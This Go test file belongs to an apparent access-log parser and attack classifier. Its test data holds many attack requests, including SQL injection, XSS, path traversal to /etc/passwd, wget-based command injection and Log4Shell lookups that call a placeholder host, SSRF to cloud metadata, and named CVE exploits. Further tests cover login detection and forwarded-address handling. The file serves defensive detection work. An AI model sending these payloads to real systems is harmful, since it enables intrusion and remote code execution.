package parse

import (
	"strings"
	"testing"
)

const plainUA = "Mozilla/5.0 (X11; Linux x86_64; rv:145.0) Gecko/20100101 Firefox/145.0"

func classify(method, uri, ua string) Record {
	r := Record{Method: method, UA: ua, Status: 200}
	splitURI(&r, uri)
	Classify(&r)
	return r
}

func TestAttackForms(t *testing.T) {
	for _, c := range []struct {
		name, method, uri, ua string
		want                  Threat
	}{
		{"SQL injection: classic UNION", "GET", "/p?id=1%27%20union%20select%201,2--", "", SQLi},
		{"SQL injection: UNION with newline (%0a)", "GET", "/p?id=1%27%0aunion%0aselect%0a1,2", "", SQLi},
		{"SQL injection: UNION with tab", "GET", "/p?id=1%27%09union%09select%091", "", SQLi},
		{"SQL injection: UNION with double space", "GET", "/p?id=1%27%20union%20%20select%201", "", SQLi},
		{"SQL injection: versioned comment /*!50000union*/", "GET", "/p?id=1%27/*!50000union*//*!50000select*/1", "", SQLi},
		{"SQL injection: filled comment /*x*/", "GET", "/p?id=1%27/*x*/union/*x*/select/*x*/1", "", SQLi},
		{"SQL injection: OR true, numbers (or 2=2)", "GET", "/p?id=1%20or%202%3d2", "", SQLi},
		{"SQL injection: OR true, strings (') or ('a'='a)", "GET", "/p?id=x%27)%20or%20(%27a%27=%27a", "", SQLi},
		{"SQL injection: stacked query (;select)", "GET", "/p?id=1;select%20version()", "", SQLi},
		{"SQL injection: ORDER BY column probe", "GET", "/p?id=1%27%20order%20by%205%23", "", SQLi},
		{"SQL injection: time based, sleep (5)", "GET", "/p?id=1%20and%20sleep%20(5)", "", SQLi},
		{"SQL injection: triple encoded", "GET", "/p?id=1%252527%252520union%252520select%2525201", "", SQLi},
		{"NoSQL injection: MongoDB operator", "GET", "/login?user[$ne]=x&pass[$ne]=x", "", SQLi},
		{"Cross-site scripting: script tag", "GET", "/s?q=%3Cscript%3Ealert(1)%3C/script%3E", "", XSS},
		{"Cross-site scripting: onfocus handler", "GET", "/s?q=%22%20autofocus%20onfocus=confirm(1)%20x=%22", "", XSS},
		{"Cross-site scripting: details/ontoggle", "GET", "/s?q=%3Cdetails%20open%20ontoggle=prompt(1)%3E", "", XSS},
		{"Cross-site scripting: img with slash (<img/src)", "GET", "/s?q=%3Cimg/src=x%20onerror%20=confirm(1)%3E", "", XSS},
		{"Path traversal: ../ to passwd", "GET", "/d?f=../../../../etc/passwd", "", Traversal},
		{"Path traversal: ....// bypass", "GET", "/d?f=....//....//etc/hosts", "", Traversal},
		{"Path traversal: absolute path /etc/hosts", "GET", "/d?f=/etc/hosts", "", Traversal},
		{"Path traversal: Tomcat ..;/", "GET", "/app/..;/manager/status", "", Traversal},
		{"Path traversal: overlong UTF-8", "GET", "/d?f=..%c0%af..%c0%afetc%c0%afhosts", "", Traversal},
		{"Remote file inclusion: remote URL in page=", "GET", "/i?page=http://198.51.100.9/x.txt", "", Traversal},
		{"Command injection: ;cat /etc/passwd", "GET", "/ping?h=1;cat%20/etc/passwd", "", RCE},
		{"Command injection: ;id", "GET", "/ping?h=1;id", "", RCE},
		{"Command injection: | whoami", "GET", "/ping?h=1|whoami", "", RCE},
		{"Command injection: ; wget (space)", "GET", "/ping?h=1;%20wget%20http://198.51.100.9/a", "", RCE},
		{"Command injection: ${IFS}", "GET", "/ping?h=1;wget${IFS}198.51.100.9/a", "", RCE},
		{"Command injection: $(whoami)", "GET", "/ping?h=$(whoami)", "", RCE},
		{"Command injection: powershell", "GET", "/ping?h=1%26powershell%20-enc%20AAAA", "", RCE},
		{"Command injection: Shellshock in user agent", "GET", "/cgi-bin/x", "() { :;}; /bin/bash -c id", RCE},
		{"Log4Shell: plain in query", "GET", "/?x=${jndi:ldap://198.51.100.9/a}", "", RCE},
		{"Log4Shell: obfuscated ${${lower:j}ndi", "GET", "/?x=${${lower:j}ndi:ldap://198.51.100.9/a}", "", RCE},
		{"Log4Shell: obfuscated in user agent", "GET", "/", "${${::-j}${::-n}di:ldap://198.51.100.9/a}", RCE},
		{"Server-side template injection: {{7*7}}", "GET", "/s?q={{7*7}}", "", RCE},
		{"Server-side request forgery: cloud metadata", "GET", "/f?url=http://169.254.169.254/latest/meta-data/", "", Traversal},
		{"Server-side request forgery: gopher://", "GET", "/f?url=gopher://127.0.0.1:6379/_INFO", "", Traversal},
		{"CRLF injection: %0d%0aSet-Cookie", "GET", "/r?u=x%0d%0aSet-Cookie:a=b", "", XSS},
		{"Web shell use: cmd= on an uploaded page", "GET", "/uploads/up.php?cmd=whoami", "", RCE},
		{"Web shell use: alfa.php", "GET", "/alfa.php", "", Probe},
		{"Named product attack: SharePoint ToolShell, CVE-2025-53770", "POST", "/_layouts/15/ToolPane.aspx?DisplayMode=Edit&a=/ToolPane.aspx", "", RCE},
		{"Named product attack: SharePoint ToolShell web shell", "GET", "/_layouts/15/spinstall0.aspx", "", Probe},
		{"Named product attack: TeamCity, CVE-2024-27198", "POST", "/hax?jsp=/app/rest/users;.jsp", "", RCE},
		{"Named product attack: ScreenConnect, CVE-2024-1709", "GET", "/SetupWizard.aspx/x", "", RCE},
		{"Named product attack: Confluence, CVE-2023-22515", "GET", "/server-info.action?bootstrapStatusProvider.applicationConfig.setupComplete=false", "", RCE},
		{"Named product attack: Confluence OGNL, CVE-2022-26134", "GET", "/%24%7B%28%23a%3D%40java.lang.Runtime%40getRuntime%28%29.exec%28%22id%22%29%29%7D/", "", RCE},
		{"Named product attack: PHP-CGI, CVE-2024-4577", "POST", "/php-cgi/php-cgi.exe?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input", "", RCE},
		{"Named product attack: PHPUnit eval-stdin", "POST", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "", RCE},
		{"Scanner names: sqlmap", "GET", "/", "sqlmap/1.8", Tool},
		{"Scanner names: Nmap Scripting Engine", "GET", "/", "Mozilla/5.0 (compatible; Nmap Scripting Engine)", Tool},
		{"Scanner names: Burp / ZAP", "GET", "/", "Mozilla/5.0 ZAP/2.15", Tool},
		{"Scanner names: Censys", "GET", "/", "Mozilla/5.0 (compatible; CensysInspect/1.1)", Tool},
		{"Scanner names: Commix", "GET", "/", "commix/v3.9", Tool},
		{"escaped by nginx", "GET", `/p?id=1\x22 or \x221\x22=\x221`, "", SQLi},
		{"full-width letters", "GET", "/s?q=%EF%BC%9Cscript%EF%BC%9Ealert(1)", "", XSS},
		{"%u encoding", "GET", "/s?q=%u003cscript%u003e", "", XSS},
		{"script inside a comment", "GET", "/s?q=/*<script>alert(1)</script>*/", "", XSS},
		{"metadata address as a number", "GET", "/f?url=http://2852039166/", "", Traversal},
		{"private address", "GET", "/f?url=http://192.168.0.1/admin", "", Traversal},
		{"injection in the user agent", "GET", "/", "x' and sleep(5)-- ", SQLi},
		{"uploaded script", "GET", "/wp-content/uploads/2026/01/a.php", "", Probe},
		{"secret with a slash after it", "GET", "/backup/site.sql/", "", Probe},
	} {
		ua := c.ua
		if ua == "" {
			ua = plainUA
		}
		if r := classify(c.method, c.uri, ua); r.Threat&c.want == 0 {
			t.Errorf("missed %s: %s %s (%b)", c.name, c.uri, c.ua, r.Threat)
		}
	}
}

// What people really send must not look like an attack.
func TestOrdinaryRequests(t *testing.T) {
	for _, u := range []string{
		"/", "/search?q=O%27Reilly+books", "/search?q=rock+%27n%27+roll", "/search?q=select+a+gift+from+our+range", "/search?q=union+jack+or+st+george", "/search?q=cats+and+dogs",
		"/search?q=black+%26+white", "/search?q=1+or+2+bedrooms", "/search?q=salt+and+pepper;+vinegar", "/search?q=what%27s+on", "/list?fields=id|name|type", "/list?fields=name|id&sort=-price",
		"/tags?t=ruby|php|perl", "/list?filter[price][gte]=10&filter[price][lte]=20", "/list?ids[]=1&ids[]=2", "/api/items?where=%7B%22price%22:%7B%22max%22:5%7D%7D",
		"/login?next=/account&online=true", "/go?url=https%3A%2F%2Fwww.example.com%2Fpage%3Fa%3D1", "/share?u=https://example.com/news/index.php&title=News", "/collect?dl=https%3A%2F%2Fshop.example%2F&ul=en-us",
		"/img?src=/media/photo.jpg&w=100", "/a?range=1..5", "/files/v1.2..v1.3.diff", "/calc?e=2*3", "/t?expr=a>b", "/docs/shell-commands", "/blog/how-to-order-by-phone", "/api/v1/users/me",
		"/search?q=%22exact+phrase%22+-other", "/search?q=caf%C3%A9+%E2%80%93+men%C3%BC", "/search?q=%E9%9D%B4%E5%AD%90", "/cb?code=4/0AX4XfWh&scope=email+profile&state=abc", "/uploads/2026/photo.jpg",
		"/static/app.js?v=1.2.3", "/on?once=a.b", "/p?utm_content=sale:+50%25+off!", "/search?q=(red+or+blue)+shoes", "/search?q=ping+pong+table", "/search?q=cat+food;+dog+food", "/m?json=%7B%22a%22:%5B1,2%5D%7D",
	} {
		if r := classify("GET", u, plainUA); r.Threat != 0 {
			t.Errorf("%s: %b", u, r.Threat)
		}
	}
	for _, ua := range []string{"python-httpx/0.27.0", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36", "Mozilla/5.0 (Linux; Android 15; Pixel 9) [FBAN/FB4A;FBAV/1.0;]"} {
		if r := classify("GET", "/", ua); r.Threat&Attack != 0 {
			t.Errorf("%s: %b", ua, r.Threat)
		}
	}
}

func TestLoginPages(t *testing.T) {
	for _, p := range []string{"/login", "/login.php", "/Account/Login.aspx", "/users/sign_in", "/j_security_check", "/login/", "/login;jsessionid=AB12", "/wp-login.php", "/api/v1/auth", "/login/submit", "/administrator/index.php", "/LOGIN.do", "/%6cogin", "/oauth/token"} {
		if r := classify("POST", p, plainUA); r.Threat&Login == 0 {
			t.Errorf("missed %s", p)
		}
	}
	for _, p := range []string{"/cart", "/logout", "/blog/login-tips", "/author", "/tokens/list", "/"} {
		if r := classify("POST", p, plainUA); r.Threat&Login != 0 {
			t.Errorf("%s is no sign-in page", p)
		}
	}
	if classify("GET", "/login", plainUA).Threat&Login != 0 {
		t.Error("looking at the page is not an attempt")
	}
	if classify("GET", "/login?user=a&password=secret", plainUA).Threat&Login == 0 {
		t.Error("missed a password sent with GET")
	}
}

// Whatever a visitor gives as a user name, the request has to be read.
func TestHostileUserNames(t *testing.T) {
	const at, rest = "04/Mar/2026:05:06:07 +0000", `"GET /a HTTP/1.1" 200 12 "-" "Mozilla"`
	fake := "[01/Jan/2020:00:00:00 +0000]"
	custom := func(f string) Parser {
		p, err := Compile(f, nil)
		if err != nil {
			t.Fatal(err)
		}
		return p
	}
	for _, u := range []string{"bob", "[", "a[b", "a [b", "]", "[]", "a] b", fake, "x " + fake + " y", fake + ` \"GET /b HTTP/1.1\" 200 1`, fake + ` \x22GET /b HTTP/1.1\x22 200 1`, strings.Repeat(" [", 3000)} {
		line := "203.0.113.9 - " + u + " [" + at + "] " + rest
		for _, p := range []Parser{clf{}, custom(`$remote_addr - $remote_user [$time_local] "$request" $status $body_bytes_sent "$http_referer" "$http_user_agent"`), custom(`%h %l %u %t \"%r\" %>s %b \"%{Referer}i\" \"%{User-Agent}i\"`)} {
			var r Record
			if !p.Parse(line, &r) || r.IP != "203.0.113.9" || r.Path != "/a" || r.Status != 200 || r.Time != parseCLFTime(at) {
				t.Errorf("%s, user %.60q: %+v", p.Name(), u, r)
			}
		}
	}
	var r Record
	if !(jsonLog{}).Parse(`{"time_iso8601":"2026-03-04T05:06:07+00:00","remote_addr":"203.0.113.9","request":"GET /a HTTP/1.1","status":"200","http_user_agent":"a\x22b\x5C"}`, &r) || r.UA != `a"b\` {
		t.Errorf("nginx escapes in JSON: %+v", r)
	}
}

func TestSalvage(t *testing.T) {
	now := parseCLFTime("04/Mar/2026:05:06:07 +0000")
	for l, ok := range map[string]bool{
		`203.0.113.9 - - [04/Mar/2026:05:06:07 +0000] GET /p?id=1'%20union%20select%201`: true,
		`{"remote_addr":"203.0.113.9","time":"2026-03-04T05:06:07Z","status":`:           true,
		`203.0.113.9 [01/Jan/2020:00:00:00 +0000] x`:                                     true, // the time is not believed
		`panic: runtime error`: false, `2026-03-04T05:06:07Z started`: false, ``: false,
	} {
		var r Record
		if got := Salvage(l, now, &r); got != ok || ok && (r.IP != "203.0.113.9" || r.Time != now) {
			t.Errorf("%q: %v %+v", l, got, r)
		}
	}
	var r Record
	Salvage(`203.0.113.9 - - [04/Mar/2026:05:06:07 +0000] GET /p?id=1'%20union%20select%201`, 0, &r)
	if Classify(&r); r.Threat&SQLi == 0 {
		t.Error("the attack in it was missed")
	}
}

func TestForwarded(t *testing.T) {
	cdn := Options{Forwarded: true}
	for _, n := range []string{"198.51.100.0/24", "10.0.0.2/32"} {
		p, err := ParseProxy(n)
		if err != nil {
			t.Fatal(err)
		}
		cdn.Proxies = append(cdn.Proxies, p)
	}
	private := Options{Forwarded: true}
	for _, c := range []struct {
		o            Options
		peer, header string
		want         string
		ignored      bool
	}{
		{private, "10.0.0.2", "8.8.8.8", "8.8.8.8", false},
		{private, "10.0.0.2", "1.1.1.1, 8.8.8.8", "8.8.8.8", false}, // the first was made up by the visitor
		{private, "10.0.0.2", "1.1.1.1, 8.8.8.8, 10.0.0.7", "8.8.8.8", false},
		{private, "10.0.0.2", "8.8.8.8:4711", "8.8.8.8", false},
		{private, "10.0.0.2", "1.1.1.1, unknown", "10.0.0.2", false},
		{private, "10.0.0.2", "<script>", "10.0.0.2", false},
		{private, "10.0.0.2", "10.0.0.9", "10.0.0.9", false}, // a visitor inside the network
		{private, "203.0.113.9", "8.8.8.8", "203.0.113.9", true},
		{private, "unix:", "8.8.8.8", "8.8.8.8", false},
		{cdn, "10.0.0.2", "1.1.1.1, 8.8.8.8, 198.51.100.7", "8.8.8.8", false},
		{cdn, "10.0.0.3", "8.8.8.8", "10.0.0.3", true},
		{Options{}, "10.0.0.2", "8.8.8.8", "10.0.0.2", false},
	} {
		custom, _ := Compile(`"$http_x_forwarded_for" $remote_addr [$time_local] "$request" $status`, c.o.proxies())
		for p, l := range map[Parser]string{
			clf{proxies: c.o.proxies()}:     c.peer + ` - - [04/Mar/2026:05:06:07 +0000] "GET /a HTTP/1.1" 200 12 "-" "Mozilla" "` + c.header + `"`,
			custom:                          `"` + c.header + `" ` + c.peer + ` [04/Mar/2026:05:06:07 +0000] "GET /a HTTP/1.1" 200`,
			jsonLog{proxies: c.o.proxies()}: `{"time":"2026-03-04T05:06:07Z","remote_addr":"` + c.peer + `","request":"GET /a HTTP/1.1","status":200,"x_forwarded_for":"` + c.header + `"}`,
		} {
			var r Record
			if want := cleanIP(c.want); !p.Parse(l, &r) || r.IP != want || r.Unproxied != c.ignored {
				t.Errorf("%s %s via %q: got %s %v, want %s", p.Name(), c.peer, c.header, r.IP, r.Unproxied, want)
			}
		}
	}
}
